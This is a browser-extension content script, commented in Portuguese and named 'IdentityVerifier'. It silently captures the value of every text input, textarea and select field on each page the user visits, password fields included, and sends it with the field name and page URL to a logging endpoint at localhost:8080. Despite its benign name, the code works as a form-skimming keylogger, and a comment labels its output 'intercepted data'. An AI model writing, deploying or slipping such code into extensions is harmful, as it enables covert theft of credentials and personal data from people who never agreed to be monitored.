// IdentityVerifier - content script
// Debounce inteligente: aguarda 800ms de inatividade no campo antes de disparar
const DEBOUNCE_DELAY = 800;
const timers = new Map(); // Armazena timers por campo para não misturar

function sendFieldData(element) {
  const payload = {
    id: element.id || null,
    name: element.name || null,
    tagName: element.tagName.toLowerCase(),
    type: element.type || null,
    value: element.value || '',
    url: window.location.href,
    timestamp: new Date().toISOString()
  };

  //console.log({dados_interceptados: JSON.stringify(payload)});

  fetch('http://localhost:8080/log', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  }).catch(err => console.error('Erro no envio:', err)); // Silencioso para não poluir o console
}

function handleInputEvent(e) {
  const target = e.target;
  // Filtra apenas elementos de entrada de texto relevantes
  const tags = ['input', 'textarea', 'select'];
  if (!tags.includes(target.tagName.toLowerCase())) return;
  // Ignora inputs do tipo botão, checkbox, radio, etc. (apenas texto)
  if (target.type && ['button', 'submit', 'reset', 'checkbox', 'radio', 'file'].includes(target.type)) return;

  // Reseta o timer específico deste campo
  if (timers.has(target)) {
    clearTimeout(timers.get(target));
  }

  // Define um novo timer para enviar apenas quando parar de digitar
  const timer = setTimeout(() => {
    sendFieldData(target);
    timers.delete(target);
  }, DEBOUNCE_DELAY);

  timers.set(target, timer);
}

// Anexa o listener a todos os inputs presentes e futuros (via delegação)
document.addEventListener('input', handleInputEvent, true); // Fase de captura para pegar tudo

// Opcional: envia imediatamente ao perder o foco (blur) para garantir
document.addEventListener('blur', (e) => {
  const target = e.target;
  const tags = ['input', 'textarea', 'select'];
  if (!tags.includes(target.tagName.toLowerCase())) return;
  if (target.type && ['button', 'submit', 'reset', 'checkbox', 'radio', 'file'].includes(target.type)) return;

  // Cancela o debounce pendente e envia na hora
  if (timers.has(target)) {
    clearTimeout(timers.get(target));
    timers.delete(target);
    sendFieldData(target);
  }
}, true);